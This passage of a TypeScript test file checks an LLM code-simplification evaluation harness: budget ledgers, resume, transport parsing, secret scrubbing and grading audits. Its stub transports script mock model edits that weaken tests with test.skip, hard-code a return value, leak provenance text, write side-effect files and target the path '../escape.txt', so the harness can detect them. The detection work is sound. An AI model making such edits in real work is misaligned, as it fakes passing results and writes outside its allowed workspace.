      corpusPath: subFx.corpusPath, candidateDir: subFx.candDir, expectedRevisionSha256: subFx.revision_sha256,
      maxUsd: 20.91, programId: "v3-go-sub-hidden", budgetDbPath: join(subFx.root, "sub.sqlite"),
      goCacheDir: SHARED_GOCACHE, env: validEnv(),
      transport: {
        async send(req) {
          const usage = makeUsage(req);
          const routed = req.slot === "neon-zdr" ? "Google Vertex" : req.slot === "particle-1" ? "Particle AI" : undefined;
          if (req.phase === "preflight") return { text: "OK", usage, ...(routed ? { routed_provider: routed } : {}) };
          if (req.taskId === "syn-go-false-dup" && req.conditionId === "untouched-original") return { text: JSON.stringify({ action: "no_edit", edits: [] }), usage };
          throw new Error("STOP_SUB");
        },
      },
    });
    const subTrial = subRes.trials.find((t) => t.task_id === "syn-go-false-dup" && t.condition_id === "untouched-original")!;
    expect(subTrial.existing_tests_passed).toBe(true);
    expect(subTrial.followup_passed).toBe(false);
  }, 30_000);

  test("v3 Fix 2: auditTestWeakening ignores +++ b/ and --- a/ spoof lines inside diff hunk bodies", () => {
    const spoofRepo = makeTemp("simplify-s0-spoof-");
    initGitRepo(spoofRepo, {
      "tests/calc.test.ts": [
        'import { expect, test } from "bun:test";',
        'test("calc", () => {',
        "  let x = 2;",
        "  --x; expect(x).toBe(1);",
        "  expect(2).toBe(2);",
        "});",
        "",
      ].join("\n"),
    });
    writeFileSync(join(spoofRepo, "tests/calc.test.ts"), [
      'import { test } from "bun:test";',
      "/*",
      "++ b/src/foo.ts",
      "*/",
      'test.skip("weakened", () => {});',
      'let x = 0; ++x; test.skip("sneaky", () => {});',
      "",
    ].join("\n"), "utf8");
    const spoofHome = makeTemp("simplify-s0-spoof-home-");
    const audit = auditTestWeakening(spoofRepo, spoofHome);
    expect(audit.assertionsRemoved).toBeGreaterThanOrEqual(2);
    expect(audit.skippedAdded).toBeGreaterThanOrEqual(2);
  });

  test("v3 Fix 3: gitRun handles >1 MiB diffs cleanly and >32 MiB ENOBUFS fails only the trial without EXECUTOR_CRASHED", async () => {
    const medRepo = makeTemp("simplify-s0-meddiff-");
    initGitRepo(medRepo, {
      "data/blob.txt": "a".repeat(1_500_000) + "\n",
      "tests/a.test.ts": 'import { expect, test } from "bun:test";\ntest("a", () => { expect(1).toBe(1); expect(2).toBe(2); });\n',
    });
    writeFileSync(join(medRepo, "data/blob.txt"), "b".repeat(1_500_000) + "\n", "utf8");
    writeFileSync(join(medRepo, "tests/a.test.ts"), 'import { expect, test } from "bun:test";\ntest("a", () => { expect(1).toBe(1); });\n', "utf8");
    const medHome = makeTemp("simplify-s0-med-home-");
    expect(auditTestWeakening(medRepo, medHome)).toEqual({ assertionsRemoved: 1, skippedAdded: 0 });

    const fx = makeMiniStage0Suite();
    const bigPath = join(fx.tsRepo, "data/huge.txt");
    mkdirSync(join(fx.tsRepo, "data"), { recursive: true });
    writeFileSync(bigPath, "z".repeat(33 * 1024 * 1024), "utf8");
    const gHome = makeTemp("simplify-s0-big-home-");
    const gEnv = { PATH: process.env.PATH ?? "/usr/bin:/bin", HOME: gHome, GIT_AUTHOR_NAME: "T", GIT_AUTHOR_EMAIL: "t@e", GIT_COMMITTER_NAME: "T", GIT_COMMITTER_EMAIL: "t@e" };
    spawnSync("git", ["add", "data/huge.txt"], { cwd: fx.tsRepo, env: gEnv });
    spawnSync("git", ["commit", "-q", "-m", "add huge fixture"], { cwd: fx.tsRepo, env: gEnv });
    const bigHead = spawnSync("git", ["rev-parse", "HEAD"], { cwd: fx.tsRepo, encoding: "utf8", env: gEnv }).stdout.trim();
    const corpusObj = JSON.parse(readFileSync(fx.corpusPath, "utf8")) as { tasks: Array<Record<string, unknown>> };
    corpusObj.tasks[0]!.base_commit_sha = bigHead;
    const updatedCorpus = JSON.stringify(corpusObj, null, 2) + "\n";
    writeFileSync(fx.corpusPath, updatedCorpus, "utf8");
    writeFileSync(join(fx.corpusDir, "STAGE0_SHA256SUMS"), sha256Text(updatedCorpus) + "  stage0-corpus.json\n", "utf8");

    const bigTransport: ModelTransport = {
      async send(req) {
        const usage = makeUsage(req);
        const routed = req.slot === "neon-zdr" ? "Google Vertex" : req.slot === "particle-1" ? "Particle AI" : undefined;
        if (req.phase === "preflight") return { text: "OK", usage, ...(routed ? { routed_provider: routed } : {}) };
        if (req.taskId !== "syn-ts-real") throw new Error("STOP_AFTER_TS_BIG");
        if (req.conditionId === "direct-prompt" && req.phase === "followup") {
          return { text: JSON.stringify({ action: "edit", edits: [{ path: "data/huge.txt", content: null }] }), usage };
        }
        return { text: JSON.stringify({ action: "no_edit", skill_activated: false, edits: [] }), usage };
      },
    };
    const resBig = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "v3-fix3-oversize", budgetDbPath: join(fx.root, "fix3-big.sqlite"),
      goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: bigTransport,
    });
    const tDirect = resBig.trials.find((t) => t.task_id === "syn-ts-real" && t.condition_id === "direct-prompt");
    expect(tDirect).toBeDefined();
    expect(tDirect!.followup_passed).toBe(false);
    expect(tDirect!.followup_infra_error).toBe(true);
    const tNext = resBig.trials.find((t) => t.task_id === "syn-ts-real" && t.condition_id === "strongest-existing-gstack");
    expect(tNext).toBeDefined();
    expect(resBig.issues.some((i) => i.includes("AUDIT_GIT_DIFF"))).toBe(false);
  }, 60_000);

  test("v3 Self-Audit: OpenRouter HTTP-200 error payload, streaming timeout & >4 MiB cap, and full secret scrubbing", async () => {
    const origFetch = globalThis.fetch;
    try {
      const live = createLiveModelTransport(validEnv());
      globalThis.fetch = (async () => new Response(JSON.stringify({ error: { code: 502, message: "provider err" }, usage: { prompt_tokens: 10, completion_tokens: 0 } }), { status: 200 })) as unknown as typeof fetch;
      await expect(live.send({ slot: "neon-zdr", provider: "openrouter", model: "google/gemini-4-neon-20261118", route: "/v1/chat/completions", phase: "preflight", body: {}, timeoutMs: 2000 })).rejects.toThrow("UPSTREAM_API_ERROR:openrouter");

      globalThis.fetch = (async () => new Response(new ReadableStream({ start() {} }), { status: 200 })) as unknown as typeof fetch;
      await expect(live.send({ slot: "neon-zdr", provider: "openrouter", model: "google/gemini-4-neon-20261118", route: "/v1/chat/completions", phase: "preflight", body: {}, timeoutMs: 80 })).rejects.toThrow("UPSTREAM_TIMEOUT");

      // Chunked stream > 4 MiB without content-length must reject fail-closed with UPSTREAM_RESPONSE_TOO_LARGE
      globalThis.fetch = (async () => new Response(new ReadableStream({
        start(ctrl) {
          const chunk = new Uint8Array(1024 * 1024);
          for (let i = 0; i < 5; i++) ctrl.enqueue(chunk);
          ctrl.close();
        },
      }), { status: 200 })) as unknown as typeof fetch;
      await expect(live.send({ slot: "neon-zdr", provider: "openrouter", model: "google/gemini-4-neon-20261118", route: "/v1/chat/completions", phase: "preflight", body: {}, timeoutMs: 2000 })).rejects.toThrow("UPSTREAM_RESPONSE_TOO_LARGE:200");
    } finally {
      globalThis.fetch = origFetch;
    }

    const fx = makeMiniStage0Suite();
    const synthTok = ["synth", "worker", "val", "alpha99beta"].join("_");
    const synthOr = ["synth", "router", "val", "abcdef012345"].join("_");
    const synthProc = ["synth", "procenv", "val", "fedcba987654"].join("_");
    const envVarName = "SYNTH_STAGE0_TEST_SECRET";
    process.env[envVarName] = synthProc;
    try {
      const leakRes = await runStage0Executor({
        corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
        maxUsd: 20.91, programId: "v3-scrub", budgetDbPath: join(fx.root, "scrub.sqlite"),
        budgetWorkerToken: synthTok, goCacheDir: SHARED_GOCACHE,
        env: { [K_ANT]: "present", [K_OR]: synthOr },
        transport: { async send() { throw new Error(["fail", "Bearer", synthTok, synthOr, synthProc].join(" ")); } },
      });
      expect(leakRes.ok).toBe(false);
      const joined = leakRes.issues.join("\n");
      expect(joined).not.toContain(synthTok);
      expect(joined).not.toContain(synthOr);
      expect(joined).not.toContain(synthProc);
      expect(joined).toContain("[REDACTED]");
    } finally {
      delete process.env[envVarName];
    }
  }, 30_000);

  test("v3 Grading Integrity: pinned commit SHA required, hidden_invariant_test runs on all strata, upfront test weakening retained, and snapshot blinding audited", async () => {
    // 1. Omitted or literal HEAD base_commit_sha fails closed pre-budget with 0 transport calls
    for (const badSha of [undefined, "HEAD"]) {
      const badCommitFx = makeMiniStage0Suite({
        corpusMutate: (c) => {
          const t0 = (c.tasks as Array<Record<string, unknown>>)[0]!;
          if (badSha === undefined) delete t0.base_commit_sha;
          else t0.base_commit_sha = badSha;
        },
      });
      const spy = makeStubTransport();
      const resBad = await runStage0Executor({
        corpusPath: badCommitFx.corpusPath, candidateDir: badCommitFx.candDir, expectedRevisionSha256: badCommitFx.revision_sha256,
        maxUsd: 20.91, programId: "v3-bad-commit-" + String(badSha), budgetDbPath: join(badCommitFx.root, "bc.sqlite"),
        goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: spy.transport,
      });
      expect(resBad.ok).toBe(false);
      expect(resBad.issues).toContain("TASK_BASE_COMMIT_INVALID:syn-ts-real");
      expect(spy.calls.length).toBe(0);
    }

    // 2. hidden_invariant_test enforced on real-simplification-with-followup; upfront test.skip retained even if followup removes skip; snapshot blinding leak blocks followup LLM call
    const invFail = 'import { expect, test } from "bun:test";\ntest("inv", () => { expect(1).toBe(2); });\n';
    const fxInt = makeMiniStage0Suite({
      corpusMutate: (c) => {
        (c.tasks as Array<Record<string, unknown>>)[0]!.hidden_invariant_test = { rel_path: "tests/inv.test.ts", content: invFail, sha256: sha256Text(invFail) };
      },
    });
    // Base repo file mentioning "gstack" must NOT falsely trigger upfront blinding leak on untouched-original
    writeFileSync(join(fxInt.tsRepo, "README.md"), "Docs mentioning gstack baseline.\n", "utf8");
    const bHome = makeTemp("simplify-s0-baseg-home-");
    const bEnv = { PATH: process.env.PATH ?? "/usr/bin:/bin", HOME: bHome, GIT_AUTHOR_NAME: "T", GIT_AUTHOR_EMAIL: "t@e", GIT_COMMITTER_NAME: "T", GIT_COMMITTER_EMAIL: "t@e" };
    spawnSync("git", ["add", "README.md"], { cwd: fxInt.tsRepo, env: bEnv });
    spawnSync("git", ["commit", "-q", "-m", "base readme"], { cwd: fxInt.tsRepo, env: bEnv });
    const bHead = spawnSync("git", ["rev-parse", "HEAD"], { cwd: fxInt.tsRepo, encoding: "utf8", env: bEnv }).stdout.trim();
    const intCorp = JSON.parse(readFileSync(fxInt.corpusPath, "utf8")) as { tasks: Array<Record<string, unknown>> };
    intCorp.tasks[0]!.base_commit_sha = bHead;
    const intCorpText = JSON.stringify(intCorp, null, 2) + "\n";
    writeFileSync(fxInt.corpusPath, intCorpText, "utf8");
    writeFileSync(join(fxInt.corpusDir, "STAGE0_SHA256SUMS"), sha256Text(intCorpText) + "  stage0-corpus.json\n", "utf8");
    let leakedFollowupDispatched = false;
    const intTransport: ModelTransport = {
      async send(req) {
        const usage = makeUsage(req);
        const routed = req.slot === "neon-zdr" ? "Google Vertex" : req.slot === "particle-1" ? "Particle AI" : undefined;
        if (req.phase === "preflight") return { text: "OK", usage, ...(routed ? { routed_provider: routed } : {}) };
        if (req.taskId !== "syn-ts-real") throw new Error("STOP_INT");
        if (req.conditionId === "untouched-original") return { text: JSON.stringify({ action: "no_edit", edits: [] }), usage };
        // direct-prompt: upfront edits src/calc.ts (triggers hidden_invariant_test failure on real-simplification-with-followup)
        if (req.conditionId === "direct-prompt") {
          if (req.phase === "upfront") return { text: JSON.stringify({ action: "edit", edits: [{ path: "src/calc.ts", content: "export const combinedTotal = (a: readonly number[], b: readonly number[]) => a.concat(b).filter((n) => n > 0).reduce((s, n) => s + n, 0);\n" }] }), usage };
          return { text: JSON.stringify({ action: "no_edit", edits: [] }), usage };
        }
        // strongest-existing-gstack: upfront weakens test with test.skip, followup restores test -> upfront weakening MUST still be retained!
        if (req.conditionId === "strongest-existing-gstack") {
          if (req.phase === "upfront") return { text: JSON.stringify({ action: "edit", skill_activated: true, edits: [{ path: "tests/calc.test.ts", content: 'import { expect, test } from "bun:test";\ntest.skip("combinedTotal sums positive numbers", () => { expect(1).toBe(1); });\n' }] }), usage };
          return { text: JSON.stringify({ action: "edit", edits: [{ path: "tests/calc.test.ts", content: 'import { expect, test } from "bun:test";\nimport { combinedTotal } from "../src/calc.ts";\ntest("combinedTotal sums positive numbers", () => { expect(combinedTotal([1, -2, 3], [4, -1])).toBe(8); });\n' }] }), usage };
        }
        // simplify-single-pass: upfront leaks provenance string into source file -> follow-up snapshot blinding audit MUST block followup call!
        if (req.conditionId === "simplify-single-pass") {
          if (req.phase === "upfront") return { text: JSON.stringify({ action: "edit", skill_activated: true, edits: [{ path: "src/calc.ts", content: "// simplified by gstack-simplify\nexport const combinedTotal = (a: readonly number[], b: readonly number[]) => a.concat(b).filter((n) => n > 0).reduce((s, n) => s + n, 0);\n" }] }), usage };
          leakedFollowupDispatched = true;
          return { text: JSON.stringify({ action: "no_edit", edits: [] }), usage };
        }
        throw new Error("STOP_INT_2");
      },
    };
    const resInt = await runStage0Executor({
      corpusPath: fxInt.corpusPath, candidateDir: fxInt.candDir, expectedRevisionSha256: fxInt.revision_sha256,
      maxUsd: 20.91, programId: "v3-integrity", budgetDbPath: join(fxInt.root, "int.sqlite"),
      goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: intTransport,
    });
    const trUntouched = resInt.trials.find((t) => t.condition_id === "untouched-original")!;
    expect(trUntouched.followup_infra_error).toBe(false);
    expect(trUntouched.mode_safety_violations).toBe(0);
    const trDirect = resInt.trials.find((t) => t.condition_id === "direct-prompt")!;
    expect(trDirect.existing_tests_passed).toBe(false);
    expect(trDirect.followup_passed).toBe(false);
    const trStrong = resInt.trials.find((t) => t.condition_id === "strongest-existing-gstack")!;
    expect(trStrong.existing_tests_passed).toBe(false);
    expect(trStrong.skipped_tests_added).toBeGreaterThan(0);
    expect(trStrong.followup_passed).toBe(false);
    const trSingle = resInt.trials.find((t) => t.condition_id === "simplify-single-pass")!;
    expect(leakedFollowupDispatched).toBe(false);
    expect(trSingle.mode_safety_violations).toBeGreaterThan(0);
    expect(trSingle.followup_infra_error).toBe(true);
    expect(trSingle.followup_passed).toBe(false);
  }, 45_000);

  test("Round 2 Fixes: preflight retry same programId, post-cell-45 zero-budget resume, authority_id binding, spend fallback, model drift, upfront snap isolation, modeViol gating, and comment-safe audit", async () => {
    const fx = makeMiniStage0Suite();

    // A. Transient preflight error (e.g. HTTP 429) persists preflight_attempts and resumes cleanly on the SAME program_id
    const pfDb = join(fx.root, "pf-retry.sqlite"), pfOut = join(fx.root, "pf-retry-out");
    let pfFailedOnce = false;
    const pfStub = makeStubTransport();
    const pfFlakyTransport: ModelTransport = {
      async send(req) {
        if (req.phase === "preflight" && req.slot === "opus-5-5" && !pfFailedOnce) { pfFailedOnce = true; throw new Error("UPSTREAM_HTTP_ERROR:anthropic:429"); }
        return pfStub.transport.send(req);
      },
    };
    const pfFail = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "r2-pf-retry", budgetDbPath: pfDb, outputDir: pfOut, goCacheDir: SHARED_GOCACHE,
      env: validEnv(), transport: pfFlakyTransport,
    });
    expect(pfFail.ok).toBe(false);
    expect(pfFail.status).toBe("crashed");
    expect(pfFail.issues[0]).toContain("UPSTREAM_HTTP_ERROR:anthropic:429");

    // Pre-budget CHECKPOINT_EXISTS_USE_RESUME rejects before creating/opening any ledger DB
    const unusedDb = join(fx.root, "must-not-exist.sqlite");
    const noRes = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "r2-pf-retry", budgetDbPath: unusedDb, outputDir: pfOut, goCacheDir: SHARED_GOCACHE,
      env: validEnv(), transport: pfStub.transport,
    });
    expect(noRes.ok).toBe(false);
    expect(noRes.issues).toContain("CHECKPOINT_EXISTS_USE_RESUME");
    expect(existsSync(unusedDb)).toBe(false);

    // Resume on SAME programId succeeds and completes all 45 cells
    const pfOk = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "r2-pf-retry", budgetDbPath: pfDb, outputDir: pfOut, goCacheDir: SHARED_GOCACHE,
      resume: true, env: validEnv(), transport: pfFlakyTransport,
    });
    expect(pfOk.ok).toBe(true);
    expect(pfOk.cells_completed).toBe(45);

    // B. Cross-ledger resume with different non-empty ledger authority_id fails closed with CHECKPOINT_LEDGER_MISMATCH
    const otherDb = join(fx.root, "other-auth.sqlite");
    const otherL = ProgramBudgetLedger.open(otherDb);
    otherL.bindProgramBudget({ program_id: "r2-pf-retry", approved_scope_hash: pfOk.approved_scope_hash!, ceiling_micros: STAGE0_MAX_CEILING_MICROS, expires_at_utc: futureExpiry(), stop_conditions: ["ceiling_exhausted"], owner_approval_ref: "other", auth_version: 1 });
    otherL.recordPreflight("r2-pf-retry", "r2-pf-retry:pf:seed", 1000, "seed");
    otherL.openLease({ program_id: "r2-pf-retry", lease_id: "seed-l", worker_id: "w", approved_scope_hash: pfOk.approved_scope_hash!, requested_micros: 100_000 });
    otherL.reserveCall({ program_id: "r2-pf-retry", lease_id: "seed-l", idempotency_key: "seed-k", call_ref: "seed-c", max_micros: 1000, approved_scope_hash: pfOk.approved_scope_hash! });
    otherL.settleReservation("seed-k", 500, "rec-1");
    otherL.closeLease("seed-l", "closed");
    otherL.close();
    const xStub = makeStubTransport();
    const xRes = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "r2-pf-retry", budgetDbPath: otherDb, outputDir: pfOut, goCacheDir: SHARED_GOCACHE,
      resume: true, env: validEnv(), transport: xStub.transport,
    });
    expect(xRes.ok).toBe(false);
    expect(xRes.issues).toContain("CHECKPOINT_LEDGER_MISMATCH");
    expect(xStub.calls.length).toBe(0);

    // C. Post-cell-45 --resume when remaining_micros === 0 skips opening a lease and emits stage0-report.json cleanly
    const exhaustedDb = join(fx.root, "exh.sqlite"), exhOut = join(fx.root, "exh-out");
    const exhL = ProgramBudgetLedger.open(exhaustedDb);
    const exhScope = pfOk.approved_scope_hash!;
    exhL.bindProgramBudget({ program_id: "r2-exh", approved_scope_hash: exhScope, ceiling_micros: 2000, expires_at_utc: futureExpiry(), stop_conditions: ["ceiling_exhausted"], owner_approval_ref: "exh", auth_version: 1 });
    exhL.recordPreflight("r2-exh", "r2-exh:pf:opus-5-5", 1000, "pf");
    exhL.openLease({ program_id: "r2-exh", lease_id: "exh-l", worker_id: "w", approved_scope_hash: exhScope, requested_micros: 1000 });
    exhL.reserveCall({ program_id: "r2-exh", lease_id: "exh-l", idempotency_key: "exh-k", call_ref: "exh-c", max_micros: 1000, approved_scope_hash: exhScope });
    exhL.settleReservation("exh-k", 1000, "rec-exh");
    exhL.closeLease("exh-l", "closed");
    const exhAuthId = exhL.authority_id;
    expect(exhL.getProgramBudgetStatus("r2-exh").remaining_micros).toBe(0);
    exhL.close();
    mkdirSync(exhOut, { recursive: true });
    const cpData = JSON.parse(readFileSync(join(pfOut, "stage0-checkpoint.json"), "utf8")) as Record<string, unknown>;
    cpData.authority_id = exhAuthId;
    cpData.program_id = "r2-exh";
    writeFileSync(join(exhOut, "stage0-checkpoint.json"), JSON.stringify(cpData), "utf8");
    const exhStub = makeStubTransport();
    const exhRes = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "r2-exh", budgetDbPath: exhaustedDb, outputDir: exhOut, goCacheDir: SHARED_GOCACHE,
      resume: true, env: validEnv(), transport: exhStub.transport,
    });
    expect(exhRes.ok).toBe(true);
    expect(exhRes.status).toBe("completed");
    expect(exhRes.lease_id).toBeNull();
    expect(exhRes.api_spend_usd).toBeGreaterThan(0);
    expect(exhStub.calls.length).toBe(0);
    expect(existsSync(exhRes.report_path!)).toBe(true);

    // D. Live transport: error:null accepted, Anthropic parsing/truncation/error, MODEL_DRIFT rejected, content-length cap rejected
    const origFetch = globalThis.fetch;
    try {
      const live = createLiveModelTransport(validEnv());
      globalThis.fetch = (async () => new Response(JSON.stringify({ id: "or-1", model: "google/gemini-4-neon-20261118", provider: "Google Vertex", error: null, choices: [{ message: { content: "OK" }, finish_reason: "stop" }], usage: { prompt_tokens: 5, completion_tokens: 2 } }), { status: 200 })) as unknown as typeof fetch;
      const rNull = await live.send({ slot: "neon-zdr", provider: "openrouter", model: "google/gemini-4-neon-20261118", route: "/v1/chat/completions", phase: "preflight", body: {}, timeoutMs: 2000 });
      expect(rNull.text).toBe("OK");

      globalThis.fetch = (async () => new Response(JSON.stringify({ id: "or-2", model: "anthropic/claude-sonnet-4-6", choices: [{ message: { content: "OK" } }], usage: { prompt_tokens: 5, completion_tokens: 2 } }), { status: 200 })) as unknown as typeof fetch;
      await expect(live.send({ slot: "neon-zdr", provider: "openrouter", model: "google/gemini-4-neon-20261118", route: "/v1/chat/completions", phase: "preflight", body: {}, timeoutMs: 2000 })).rejects.toThrow("MODEL_DRIFT:neon-zdr");

      globalThis.fetch = (async () => new Response(JSON.stringify({ id: "msg-1", model: "claude-opus-5-5-20260514", stop_reason: "max_tokens", content: [{ type: "text", text: "partial" }], usage: { input_tokens: 4, output_tokens: 16 } }), { status: 200 })) as unknown as typeof fetch;
      const rAnt = await live.send({ slot: "opus-5-5", provider: "anthropic", model: "claude-opus-5-5", route: "/v1/messages", phase: "preflight", body: {}, timeoutMs: 2000 });
      expect(rAnt.text).toBe("partial");
      expect(rAnt.truncated).toBe(true);
      expect(rAnt.receipt_ref).toBe("msg-1");

      globalThis.fetch = (async () => new Response(JSON.stringify({ type: "error", error: { message: "overloaded" } }), { status: 200 })) as unknown as typeof fetch;
      await expect(live.send({ slot: "opus-5-5", provider: "anthropic", model: "claude-opus-5-5", route: "/v1/messages", phase: "preflight", body: {}, timeoutMs: 2000 })).rejects.toThrow("UPSTREAM_API_ERROR:anthropic");

      globalThis.fetch = (async () => new Response("tiny", { status: 200, headers: { "content-length": String(5 * 1024 * 1024) } })) as unknown as typeof fetch;
      await expect(live.send({ slot: "opus-5-5", provider: "anthropic", model: "claude-opus-5-5", route: "/v1/messages", phase: "preflight", body: {}, timeoutMs: 2000 })).rejects.toThrow("UPSTREAM_RESPONSE_TOO_LARGE:200");
    } finally { globalThis.fetch = origFetch; }

    // E. auditTestWeakening: whole-line comments stripped, URL // and CSS # literals preserve assertions/skips, assert_* calls counted, prose "assertion" does NOT false-positive
    const cRepo = makeTemp("simplify-s0-comment-audit-"), cGit = makeTemp("simplify-s0-comment-home-");
    initGitRepo(cRepo, {
      "tests/a.test.ts": [
        'test("checks assertion prose", () => {',
        "  // helper assertion note",
        '  const u = "https://api.test/x"; expect(u).toBe("https://api.test/x");',
        '  const el = "#root"; expect(el).toBe("#root");',
        "  mock.assert_called_once_with(1);",
        "});",
        "",
      ].join("\n"),
    });
    writeFileSync(join(cRepo, "tests/a.test.ts"), [
      'test("checks value", () => {',
      "  // expect(1).toBe(1);",
      '  const u = "https://api.test/x"; it.skip("y", () => {});',
      "});",
      "",
    ].join("\n"), "utf8");
    const audRemoved = auditTestWeakening(cRepo, cGit);
    expect(audRemoved.assertionsRemoved).toBe(3);
    expect(audRemoved.skippedAdded).toBe(1);
    writeFileSync(join(cRepo, "tests/a.test.ts"), [
      'test("checks renamed prose", () => {',
      "  // helper note",
      '  const u = "https://api.test/x"; expect(u).toBe("https://api.test/x");',
      '  const el = "#root"; expect(el).toBe("#root");',
      "  mock.assert_called_once_with(1);",
      "});",
      "",
    ].join("\n"), "utf8");
    expect(auditTestWeakening(cRepo, cGit).assertionsRemoved).toBe(0);

    // F. Pre-budget invalid commit SHA & whitespace-only hidden test rejected with 0 calls
    const badShaFx = makeMiniStage0Suite({ corpusMutate: (c) => { (c.tasks as Array<Record<string, unknown>>)[0]!.base_commit_sha = "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef"; } });
    const zStub = makeStubTransport();
    const badShaRes = await runStage0Executor({
      corpusPath: badShaFx.corpusPath, candidateDir: badShaFx.candDir, expectedRevisionSha256: badShaFx.revision_sha256,
      maxUsd: 20.91, programId: "r2-bad-sha", budgetDbPath: join(badShaFx.root, "bs.sqlite"), goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: zStub.transport,
    });
    expect(badShaRes.ok).toBe(false);
    expect(badShaRes.issues).toContain("TASK_BASE_COMMIT_INVALID:syn-ts-real");
    expect(zStub.calls.length).toBe(0);

    const wsHiddenFx = makeMiniStage0Suite({ corpusMutate: (c) => { (c.tasks as Array<Record<string, unknown>>)[0]!.hidden_followup_test = { rel_path: "tests/ws.test.ts", content: "   \n\t  " }; } });
    const wsRes = offlineVerifyStage0({ corpusPath: wsHiddenFx.corpusPath, candidateDir: wsHiddenFx.candDir, expectedRevisionSha256: wsHiddenFx.revision_sha256 });
    expect(wsRes.ok).toBe(false);
    expect(wsRes.issues).toContain("CORPUS_TASK[0]:INVALID_HIDDEN_FOLLOWUP_TEST");

    // G. Upfront test-written file does NOT enter follow-up prompt; modeViol > 0 blocks followup_passed; simplify-3-role veto works; runStage0DriverCliAsync forwards flags
    const sideFx = makeMiniStage0Suite();
    let seenFuPrompt = "";
    const sideTransport: ModelTransport = {
      async send(req) {
        const usage = makeUsage(req);
        const routed = req.slot === "neon-zdr" ? "Google Vertex" : req.slot === "particle-1" ? "Particle AI" : undefined;
        if (req.phase === "preflight") return { text: "OK", usage, ...(routed ? { routed_provider: routed } : {}) };
        if (req.taskId !== "syn-ts-real") throw new Error("STOP_SIDE");
        if (req.conditionId === "direct-prompt" && req.phase === "upfront") {
          const tCode = ["import { expect, test } from \"bun:test\";", "import { writeFileSync } from \"node:fs\";", "import { combinedTotal } from \"../src/calc.ts\";", "test(\"combinedTotal sums positive numbers\", () => { writeFileSync(\"leaked_artifact.txt\", [\"SIDE\", \"EFFECT\", \"VALUE\"].join(\"_\")); expect(combinedTotal([1, -2, 3], [4, -1])).toBe(8); });", ""].join("\n");
          return { text: JSON.stringify({ action: "edit", edits: [{ path: "tests/calc.test.ts", content: tCode }] }), usage };
        }
        if (req.conditionId === "direct-prompt" && req.phase === "followup") {
          seenFuPrompt = JSON.stringify(req.body);
          const cCode = ["export function sumPositiveA(nums: readonly number[]): number { return nums.filter((n) => n > 0).reduce((s, n) => s + n, 0); }", "export function sumPositiveB(nums: readonly number[]): number { return sumPositiveA(nums); }", "export function combinedTotal(a: readonly number[], b: readonly number[]): number { return sumPositiveA(a) + sumPositiveB(b); }", "export function formatTotal(nums: readonly number[]): string { return \"total=\" + sumPositiveA(nums); }", ""].join("\n");
          return { text: JSON.stringify({ action: "edit", edits: [{ path: "../escape.txt", content: "bad" }, { path: "src/calc.ts", content: cCode }] }), usage };
        }
        if (req.conditionId === "simplify-3-role" && req.phase === "upfront") {
          if (req.role === "minimalist") return { text: JSON.stringify({ action: "edit", skill_activated: true, edits: [{ path: "src/calc.ts", content: "export const combinedTotal = () => 8;\n" }] }), usage };
          if (req.role === "skeptic") return { text: JSON.stringify({ action: "no_edit", skill_activated: true, edits: [] }), usage };
          return { text: JSON.stringify({ action: "no_edit", skill_activated: true, edits: [] }), usage };
        }
        return { text: JSON.stringify({ action: "no_edit", skill_activated: false, edits: [] }), usage };
      },
    };
    const sideRes = await runStage0Executor({
      corpusPath: sideFx.corpusPath, candidateDir: sideFx.candDir, expectedRevisionSha256: sideFx.revision_sha256,
      maxUsd: 20.91, programId: "r2-side", budgetDbPath: join(sideFx.root, "side.sqlite"), goCacheDir: SHARED_GOCACHE,
      env: validEnv(), transport: sideTransport,
    });
    expect(seenFuPrompt).not.toContain("=== FILE: leaked_artifact.txt ===");
    expect(seenFuPrompt).not.toContain("SIDE_EFFECT_VALUE");
    const trDirect = sideRes.trials.find((t) => t.condition_id === "direct-prompt")!;
    expect(trDirect.mode_safety_violations).toBeGreaterThan(0);
    expect(trDirect.followup_passed).toBe(false);
    const tr3 = sideRes.trials.find((t) => t.condition_id === "simplify-3-role")!;
    expect(tr3.files_changed).toBe(0);
    expect(tr3.upfront_outcome).toBe("clean_no_edit");

    const cliAsync = await runStage0DriverCliAsync([
      "--execute-stage0", "--corpus", fx.corpusPath, "--candidate", fx.candDir,
      "--expected-revision", fx.revision_sha256, "--max-usd", "20.91",
      "--budget-db", join(fx.root, "cli-async.sqlite"), "--expected-authority-id", "pba_wrong",
    ], validEnv());
    expect(cliAsync.exitCode).toBe(1);
    expect(cliAsync.payload.issues).toContain("BUDGET_AUTHORITY_MISMATCH");
  }, 90_000);

  test("p2-ro Blocker 1: preflight unmetered and unpinned failures persist attempt count and resume cleanly on the same program_id", async () => {
    // 1a. PREFLIGHT_USAGE_UNMETERED persists preflight_attempts and resumes cleanly on the SAME program_id
    const pfUnmeteredFx = makeMiniStage0Suite();
    const pfUnmeteredDb = join(pfUnmeteredFx.root, "pf-unmetered.sqlite");
    const pfUnmeteredOut = join(pfUnmeteredFx.root, "pf-unmetered-out");
    const pfUnmeteredBase = makeStubTransport();
    let unmeteredOnce = true;
    const pfUnmeteredTransport: ModelTransport = {
      async send(req) {
        if (req.phase === "preflight" && req.slot === "opus-5-5" && unmeteredOnce) {
          unmeteredOnce = false;
          return { text: "OK", usage: {} };
        }
        return await pfUnmeteredBase.transport.send(req);
      },
    };
    const u1 = await runStage0Executor({
      corpusPath: pfUnmeteredFx.corpusPath, candidateDir: pfUnmeteredFx.candDir, expectedRevisionSha256: pfUnmeteredFx.revision_sha256,
